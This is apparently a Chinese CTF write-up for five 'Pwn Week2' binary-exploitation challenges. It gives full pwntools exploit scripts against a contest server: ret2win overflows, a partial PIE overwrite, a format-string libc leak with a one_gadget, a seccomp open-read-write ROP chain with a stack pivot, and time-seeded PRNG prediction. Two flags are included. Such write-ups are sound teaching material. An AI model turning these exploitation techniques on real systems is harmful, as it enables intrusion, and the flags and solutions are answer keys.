---
title: Pwn - Week2
status: published
pubDate: 2026-12-01
type: PWN
tags:
- buffer-overflow
- function-pointer-overwrite
- ret2win
- pie
- partial-overwrite
- format-string
- libc-leak
- one-gadget
- seccomp
- stack-pivot
- rop
- orw
- prng
- seed-recovery
- pwntools
- gdb
---
### 01 Bird Post Office
#### 题目
这是你在小鸟邮局工作的第一天，好像要送两封信呢，你能送到吗？ “吡....吡...新人先生，不要擅自改信的内容呀！”


<a href="/Download/WpCTF/Comp/P26/Pwn/bird_post_office.zip" download>
    文件
</a>

#### 答案
#### 过程
<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/1.png" alt="" style="max-width: 80%; height: auto;">

无PIE保护

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/2.png" alt="" style="max-width: 80%; height: auto;">

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/3.png" alt="" style="max-width: 80%; height: auto;">

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/4.png" alt="" style="max-width: 80%; height: auto;">

有后门，并且还有函数调用后门，这里判断ptr是否是正常的发送，或者是否是win，如果是后门也能执行

那这里直接想办法覆盖ptr就行了

用gdb打个断点看看

b *0x401591

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/5.png" alt="" style="max-width: 80%; height: auto;">

letter跟ptr相差了128，因此中间填充128个字符即可覆盖掉ptr[2]

```python
import sys
from pwn import *
from pathlib import Path

bap = Path("/mnt/d/__Work_Station/_Codex/ctf")

# p = process(str(bap / "bird_post_office" / "bird"))
p = remote("challenge1.pctf.top", 44371)

# context.log_level = 'debug'W

elf_b = ELF(str(bap / "bird_post_office" / "bird"))
win = elf_b.symbols["win"]

p.recvuntil("内容呢？".encode())

pl = b"A" * (8 * 16)
pl += p64(win)

p.send(pl)

p.interactive()
```

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/6.png" alt="" style="max-width: 80%; height: auto;">

### 02 Blind_Pie
#### 题目
报上名字、存好资料、说声再见——一个毫无破绽的用户登记服务。除了档案室深处那间没人知道门牌号的调试室，和一张被烧掉6个字节的地址条。


<a href="/Download/WpCTF/Comp/P26/Pwn/Blind_Pie" download>
    文件
</a>

#### 答案
PCTF{0b9a8ec4-4e25-4d2d-a0d4-711d087d5b1f}

#### 过程
<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/7.png" alt="" style="max-width: 80%; height: auto;">

PIE保护开了，但是栈没开

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/8.png" alt="" style="max-width: 80%; height: auto;">

这里把a1写入了41个字符

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/9.png" alt="" style="max-width: 80%; height: auto;">

然后这里继续往a1写入内容，决定写入多少的是（a1 + 180）也就是上一个函数复制的最后一个字符

因此只要把a1 + 180这个字符拉的非常大就能复制进去一堆东西

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/10.png" alt="" style="max-width: 80%; height: auto;">

这里写入的都是v1，也就是rbp - 0xC0的位置，距离rbp + 8相差200

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/11.png" alt="" style="max-width: 80%; height: auto;">

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/12.png" alt="" style="max-width: 80%; height: auto;">

有后门函数，但是由于存在PIE，基地址是随机的，因此不能全部覆盖，这里采用覆盖最低两位的方式

由于存在栈平衡，即使开启了PIE，最低两位也是基本上不会变动的，因此可以直接覆盖掉

这里存在几个坑，fgets在接收的时候如果没收到\x00，就会把缓冲区后续全部填充为\x00，因此a1 + 180这个大小不能无限制大，只能取\xca，即202

也因此，payload2最后不能发送0x0900，因为一旦识别到0x00就会直接截断

```python
import sys
from pwn import *
from pathlib import Path

# bap = Path("/mnt/d/__Work_Station/_Codex/ctf")

# p = process(str(bap / "Blind_Pie"))
p = remote("challenge1.pctf.top", 46163)

# p.recvuntil(b"name\n")

pl1 = b"A" * 40 + b"\xca"
p.sendline(pl1)

# p.recvuntil(b"data\n")

pl2 = b"A" * 200
pl2 += p64(0x0901)
p.sendline(pl2)

# p.recvuntil(b"Done.\n")

p.sendline(b"sh")
p.interactive()
```

另外这题还存在点问题，不知道为什么接收不了消息，明明本地都能接收的说，大概是服务器太烂了吧（（（

### 03 Ret2xhh400
#### 题目
xhh说普通的栈溢出太简单了，他决定让这题不太普通。额....话说，不往栈上的局部变量写值这怎么覆盖栈上的返回地址呢，难道说另有出路？？？


<a href="/Download/WpCTF/Comp/P26/Pwn/Ret2xhh400.zip" download>
    文件
</a>

#### 答案
#### 过程
<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/13.png" alt="" style="max-width: 80%; height: auto;">

全开了说是

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/14.png" alt="" style="max-width: 80%; height: auto;">

这里有个格式化输出，而决定输出啥的是一个变量

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/15.png" alt="" style="max-width: 80%; height: auto;">

可以看到，fmt就在name后面，能输入0x18也就是24位，而name仅仅16位，因此覆写溢出了，可以覆盖fmt的开头

因此可以使用%p来尝试泄露指针

现在有几种选择，其一是泄露name的地址来算PIE基址，其二是尝试泄露libc的基址

会发现，这个程序中并没有后门，因此泄露PIE基址并不能调用什么后门函数，只能尝试泄露libc的某个函数的地址

```python
bap = Path("/mnt/d/__Work_Station/_Codex/ctf")
pwnp = str(bap / "Ret2xhh400" / "pwn")
libc = ELF(str(bap / "Ret2xhh400"/ "libc.so.6"))
ld = str(bap / "Ret2xhh400"/ "ld-linux-x86-64.so.2")

for i in range(50):
    p = process([ld, "--library-path", str(bap / "Ret2xhh400"), pwnp])
    # p = remote("challenge1.pctf.top", 44898)

    p.recvuntil(b"name?\n")

    libs = p.libs()

    for path, addr in libs.items():
        if path.endswith("libc.so.6"):
            print("libc path:", path)
            print("libc base:", hex(addr))

    pl1 = b"A" * 16 + f"%{i}$p".encode()
    p.send(pl1)

    leak = p.recvuntil(b"So you").decode().strip("So you")[2:]
    print(f"{i} - 0x{leak}")

    p.close()
```

于是开始尝试泄露栈上面的地址

会得到一堆输出，目前只能推测libc的这个残留出口，应该是0x7啥开头的，并且还知道，基址应该是4096也就是0x1000的倍数

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/16.png" alt="" style="max-width: 80%; height: auto;">

比方说7就是一个值得注意的项，

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/17.png" alt="" style="max-width: 80%; height: auto;">

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/18.png" alt="" style="max-width: 80%; height: auto;">

也就是说firefly相对于头的偏移是0x4060

可以看到，firefly的基址跟7的末4位就一样，也就是说7就能拿来泄露PIE的基址（即7这个值 - 0x4060）

同理

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/19.png" alt="" style="max-width: 80%; height: auto;">

最终会比对到29，假设29是的话，那么就是说基址跟29这里差了0x29d90

既已知我们的目的是泄露libc的某个地址，那就去libc中去看

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/20.png" alt="" style="max-width: 80%; height: auto;">

欸这里刚好call了一个三个参数的函数（edi、rsi、rdx），合理推测很可能就是这里call了main，然后call把返回的地址也就是call后面的一个命令的地址，也就是0x29d90，压入栈

于是合理推断出，%29$p即可泄露libc调用main后返回的位置，然后偏移是0x29d90

```python
p.recvuntil(b"name?\n")

pl1 = b"A" * 16 + f"%29$p".encode()
p.send(pl1)

leak = p.recvuntil(b"So you").decode().strip("So you")[2:]
base = int(leak, 16) - 0x29d90

print(hex(base))
```

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/21.png" alt="" style="max-width: 80%; height: auto;">

确实拿到了一份0x1000的整数倍地址

然后就需要考虑如何找后门了，由于最终调用的是ptr

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/22.png" alt="" style="max-width: 80%; height: auto;">

可以看到，这里加载了rax + 0xC0的位置的8字节存入rax作为函数加载

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/23.png" alt="" style="max-width: 80%; height: auto;">

而很巧的是read刚好可以把这8字节覆盖掉

因此第二份payload需要填充垃圾字节就是0xC0个

然后找怎么获取加载后门的函数

由于这题开了一堆保护，因此不能去找system，把binsh弹进去（而且空间也不够，只能弹一个函数地址进去）

因此需要找一个one_gadget，也就是说，执行完能直接获取权限的函数

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/24.png" alt="" style="max-width: 80%; height: auto;">

直接用one_gadget查

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/25.png" alt="" style="max-width: 80%; height: auto;">

最终利用这个，因为前面r13刚好被清空（0x5552EE那一行）（反正这里也没几个，实在不行一个一个试就行了）

#### 完整代码
```python
from pwn import *
from pathlib import Path

# bap = Path("/mnt/d/__Work_Station/_Codex/ctf")
# pwnp = str(bap / "Ret2xhh400" / "pwn")
# libc = ELF(str(bap / "Ret2xhh400"/ "libc.so.6"))
# ld = str(bap / "Ret2xhh400"/ "ld-linux-x86-64.so.2")

# p = process([ld, "--library-path", str(bap / "Ret2xhh400"), pwnp])
p = remote("challenge1.pctf.top", 44898)


p.recvuntil(b"name?\n")

pl1 = b"A" * 16 + f"%29$p".encode()
p.send(pl1)

leak = p.recvuntil(b"So you").decode().strip("So you")[2:]
base = int(leak, 16) - 0x29d90

# print(hex(base))

p.recvuntil(b"to do.\n")

pl2 = b'A' * 0xc0 + p64(base + 0xebca2)
p.send(pl2)

p.interactive()
```

### 04 Sandbox
#### 题目
神秘的沙箱，好像能封禁些东西呢，你怎么办呢？好像拿shell也只是为了flag？那能不能一步到位直接...？


<a href="/Download/WpCTF/Comp/P26/Pwn/Sandbox.rar" download>
    文件
</a>

#### 答案
#### 过程
<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/26.png" alt="" style="max-width: 80%; height: auto;">

保护无栈跟PIE

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/27.png" alt="" style="max-width: 80%; height: auto;">

main里面有俩函数

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/28.png" alt="" style="max-width: 80%; height: auto;">

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/29.png" alt="" style="max-width: 80%; height: auto;">

一个给了0x800的区域可以写入数据，最终写道了0x404040的位置

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/30.png" alt="" style="max-width: 80%; height: auto;">

一个给了16字节的栈溢出空间

然后看看沙箱到底给了啥

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/31.png" alt="" style="max-width: 80%; height: auto;">

第一个38指PR_SET_NO_NEW_PRIVS，也就是说不允许进程通过任何方式获得新权限

1指NO_NEW_PRIVS，禁止进程通过执行新程序而获得额外的权限

然后return回去的prctl，22指PR_SET_SECCOMP，用来设置当前进程的 Seccomp 安全模式

1指SECCOMP_MODE_FILTER，白名单

后面就是参数，&prog，这玩意指向一个结构体

```c
struct sock_fprog 
{
    unsigned short len;
    struct sock_filter *filter;
};
```

前面是长度，也就是说多少条指令

后面指向的存了啥指令的数组的指针

上面LOWORD(v7) = 9，说明9条

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/32.png" alt="" style="max-width: 80%; height: auto;">

v7是开头，也就是说后面应该都是结构体中的东西

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/33.png" alt="" style="max-width: 80%; height: auto;">

而且后续结构很工整，其中每一组第一个就对应的是啥命令

这里能看出来，允许了以下命令

open openat read write exit exit_group

那么也就是说，这题要干的就是ORW（Open Read Write），通过打开flag，把flag读入缓冲区，write出来

也就是说，第一处0x800的那里，构造一个用来执行ORW的东西 ，然后溢出那里跳过去

首先是，需要能把参数弹入rdi、rsi、rdx这三个寄存器中去

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/34.png" alt="" style="max-width: 80%; height: auto;">

找到了rdi跟rsi的寄存器操作，但是没有rdx，那想办法找能间接操作rdx的

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/35.png" alt="" style="max-width: 80%; height: auto;">

很好，看起来rdx操作不了了，去libc上看看

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/36.png" alt="" style="max-width: 80%; height: auto;">

本次采用这个

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/37.png" alt="" style="max-width: 80%; height: auto;">

这里有个leave指令可以直接利用，目的是返回这俩函数执行之前

```python
import sys
from pwn import *
from pathlib import Path

context.log_level = 'debug'

bap = Path("/mnt/d/__Work_Station/_Codex/ctf")
pwnp = str(bap / "Sandbox" / "pwn")
elfp = ELF(pwnp)
libc = ELF(str(bap / "Sandbox"/ "libc.so.6"))
ld = str(bap / "Sandbox" / "ld-linux-x86-64.so.2")
p = process([ld, "--library-path", str(bap / "Sandbox"), pwnp])

# p = remote("challenge1.pctf.top", 44898)

plt = elfp.plt["puts"]
got = elfp.got["read"]

ret_f = ROP(elfp).find_gadget(['ret'])
if not ret_f:
    sys.exit(1)
ret = ret_f.address

rdi = 0x4016a3
bss = 0x404800

p.recvuntil(b"route:\n")

print(f"Target PID: {p.pid}")
input("GDB")

pl1 = p64(0)
pl1 += p64(ret)
pl1 += p64(rdi)
pl1 += p64(got)
pl1 += p64(plt)
pl1 += p64(ret)
pl1 += p64(0x40152e)
pl1 = b"\x00" * (bss - 0x404040) + pl1
p.send(pl1)

p.recvuntil(b"scroll:\n")

pl2 = b"A" * 0x20
pl2 += p64(bss)
pl2 += p64(0x40134D)
p.send(pl2)

p.recvuntil(b"dark...\n")
rec = p.recvuntil(b"roll:\n")

print(rec)

p.interactive()
```

这里bss采用0x404800而非0x404040，这是因为，push是往低地址增长的，因此如果bss给的是0x404040的话，就会往低地址覆盖而非高地址覆盖，而沙盒分配给我们的内存是从0x404040开始往下的0x800字节，即0x404040 到 0x404840

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/38.png" alt="" style="max-width: 80%; height: auto;">

确实泄露出来了

```python
leak = u64(rec[:6].ljust(8, b'\x00'))

base = leak - libc.sym['read']

print(hex(base))
```

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/39.png" alt="" style="max-width: 80%; height: auto;">

确实能泄露出来base

此刻已经重新返回了pl1发送前的位置，因此可以再次发送pl1，来ORW flag文件

```python
rsi = 0x4016a1
rdx = 0x09f3a9

rdx += base

pl3 = p64(0)
pl3 += p64(rdi) + p64(bss + 0x300)
pl3 += p64(rsi) + p64(0) + p64(0)
pl3 += p64(rdx) + p64(0) + p64(0) + p64(0)
pl3 += p64(plt_open)
pl3 += p64(rdi) + p64(6)
pl3 += p64(rsi) + p64(bss + 0x400) + p64(0)
pl3 += p64(rdx) + p64(0x100) + p64(0) + p64(0)
pl3 += p64(plt_read)
pl3 += p64(rdi) + p64(1)
pl3 += p64(rsi) + p64(bss + 0x400) + p64(0)
pl3 += p64(rdx) + p64(0x100) + p64(0) + p64(0)
pl3 += p64(plt_write)
pl3 += p64(rdi) + p64(0)
pl3 += p64(ret)
pl3 += p64(plt_exit)

pl3 = pl3.ljust(0x300, b'\x00')
pl3 += b"flag\x00"
```

分别是

open("file", 0, 0)

read(6, buf, 0x100)

write(1, buf, 0x100)

read第一个参数是几是试出来的，本地是3，但是远程3并没有，因此开始往4、5、6去试，6出了

然后再构造第四个payload启动它

```python
p.recvuntil(b"scroll:")

pl4 = b'A' * 0x20
pl4 += p64(bss)
pl4 += p64(0x40134D)

p.send(pl4)

rec2 = p.recvrepeat(3)

print(rec2)

p.interactive()
```

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/40.png" alt="" style="max-width: 80%; height: auto;">

#### 完整代码
```python
import sys
from pwn import *
from pathlib import Path

# context.log_level = 'debug'

bap = Path("/mnt/d/__Work_Station/_Codex/ctf")
pwnp = str(bap / "Sandbox" / "pwn")
elfp = ELF(pwnp)
libc = ELF(str(bap / "Sandbox"/ "libc.so.6"))
ld = str(bap / "Sandbox" / "ld-linux-x86-64.so.2")
# p = process([ld, "--library-path", str(bap / "Sandbox"), pwnp])

p = remote("challenge1.pctf.top", 44082)

plt = elfp.plt["puts"]
got = elfp.got["read"]

plt_open = elfp.plt['open']
plt_read = elfp.plt['read']
plt_write = elfp.plt['write']
plt_exit = elfp.plt['exit']

ret_f = ROP(elfp).find_gadget(['ret'])
if not ret_f:
    sys.exit(1)
ret = ret_f.address

rdi = 0x4016a3
rsi = 0x4016a1
rdx = 0x09f3a9
bss = 0x404040


p.recvuntil(b"route:")

pl1 = p64(0)
pl1 += p64(ret)
pl1 += p64(rdi)
pl1 += p64(got)
pl1 += p64(plt)
pl1 += p64(ret)
pl1 += p64(0x40152e)
pl1 = b"\x00" * (0x400) + pl1

pl1 += p64(ret)
pl1 += p64(0x40155b)
p.send(pl1)

p.recvuntil(b"scroll:")

pl2 = b"A" * 0x20
pl2 += p64(bss + 0x400)
pl2 += p64(0x40134D)
p.send(pl2)

p.recvuntil(b"dark...\n")

rec = p.recvuntil(b"route:")
leak = u64(rec[:6].ljust(8, b'\x00'))
base = leak - libc.sym['read']

rdx += base

pl3 = p64(0)
pl3 += p64(rdi) + p64(bss + 0x300)
pl3 += p64(rsi) + p64(0) + p64(0)
pl3 += p64(rdx) + p64(0) + p64(0) + p64(0)
pl3 += p64(plt_open)
pl3 += p64(rdi) + p64(6)
pl3 += p64(rsi) + p64(bss + 0x400) + p64(0)
pl3 += p64(rdx) + p64(0x100) + p64(0) + p64(0)
pl3 += p64(plt_read)
pl3 += p64(rdi) + p64(1)
pl3 += p64(rsi) + p64(bss + 0x400) + p64(0)
pl3 += p64(rdx) + p64(0x100) + p64(0) + p64(0)
pl3 += p64(plt_write)
pl3 += p64(rdi) + p64(0)
pl3 += p64(ret)
pl3 += p64(plt_exit)

pl3 = pl3.ljust(0x300, b'\x00')
pl3 += b"flag\x00"

p.send(pl3)

p.recvuntil(b"scroll:")

pl4 = b'A' * 0x20
pl4 += p64(bss)
pl4 += p64(0x40134D)

p.send(pl4)

rec2 = p.recvrepeat(2)

print(rec2)

p.interactive()
# p.close()
```

### 05 老实赚钱，很枯燥吧
#### 题目
老实赚钱，很枯燥吧？ 不如来玩刮刮乐吧 哪有小孩天天哭，哪有土块天天输！


<a href="/Download/WpCTF/Comp/P26/Pwn/guaguale.zip" download>
    文件
</a>

#### 答案
PCTF{1da7b8c5-1cac-405c-a260-c4b78134bbbe}

#### 过程
天台.jpg（）

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/41.png" alt="" style="max-width: 80%; height: auto;">

srand里面设置了种子，为当前时间，按秒计算，那就可以预测伪随机数了

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/42.png" alt="" style="max-width: 80%; height: auto;">

在选项5（就是看别人赚钱那里），也会消耗rand

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/43.png" alt="" style="max-width: 80%; height: auto;">

以选项4为例，只要随机数模100后，小于预设值，就能拿奖

那也就是说，

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/44.png" alt="" style="max-width: 80%; height: auto;">

假设预测出来的值是对应区间的，（比方说是23，就选2），就去选对应区间即可

首先是筛选种子

```python
import sys
from pwn import *
from pathlib import Path

bap = Path("/mnt/d/__Work_Station/_Codex/ctf")
pwnp = str(bap / "guaguale" / "guaguale")

elfp = ELF(pwnp)

import time
import ctypes

libc = ctypes.CDLL("libc.so.6")

t0 = int(time.time())

# p = process(pwnp)
p = remote("challenge1.pctf.top", 33185)
p.recvuntil(b"> ")

t1 = int(time.time())

cands = []
idx = 0
for seed in range(t0 - 5, t1 + 5):
    libc.srand(seed)
    cands.append((seed, [libc.rand() for _ in range(10000)]))

while len(cands) > 1:
    p.sendline(b"5")
    p.recvline()
    rec = p.recvline().decode("utf-8")

    suc = False
    if "刮中了" in rec:
        suc = True
    print(suc)
    print(rec)

    new_cands = []
    for seed, seq in cands:
        if ((seq[idx] % 100 <= 29) == suc):
            new_cands.append((seed, seq))

    p.recvuntil("溜了溜了\n".encode())

    cands = new_cands
    idx += 1


if not len(cands) == 1:
    print("并非此刻喵")
    sys.exit(1)
rands = cands[0][1]
```

由于连接服务器存在延迟问题，需要筛选一下种子，找到合适的

这里采用的时间间隙是：开启服务器之前（也就是p实例化之前）到接收到消息之后，那么选用的秒肯定在这之间

由于正确的那个肯定一直能预测准确，直到筛到只剩一个的时候，肯定就对了

然后在本地先用几个验证一下是不是对的

```python
print("test:")
for _ in range(10):
    p.sendline(b"5")
    p.recvline()
    rec = p.recvline().decode("utf-8")

    suc = False
    if "刮中了" in rec:
        suc = True
    print(suc)
    print(rec.strip())

    print(rands[idx] % 100 <= 29)
    print()

    p.recvuntil("溜了溜了\n".encode())
    idx += 1
```

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/45.png" alt="" style="max-width: 80%; height: auto;">

对的，那么开始，我的回合，抽卡！

```python
money = 100
for r in rands[idx:]:
    if money >= 10000:
        p.sendline(b"6")
        p.interactive()
        break

    x = r % 100

    if r % 100000 == 0:
        choice = 4
        money += 199950
    elif x < 10:
        choice = 4
        money += 150
    elif x < 20:
        choice = 3
        money += 70
    elif x < 30:
        choice = 2
        money += 40
    elif x < 40:
        choice = 1
        money += 10
    else:
        choice = 5

    p.sendline(str(choice).encode())
```

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W2/Pwn/46.png" alt="" style="max-width: 80%; height: auto;">

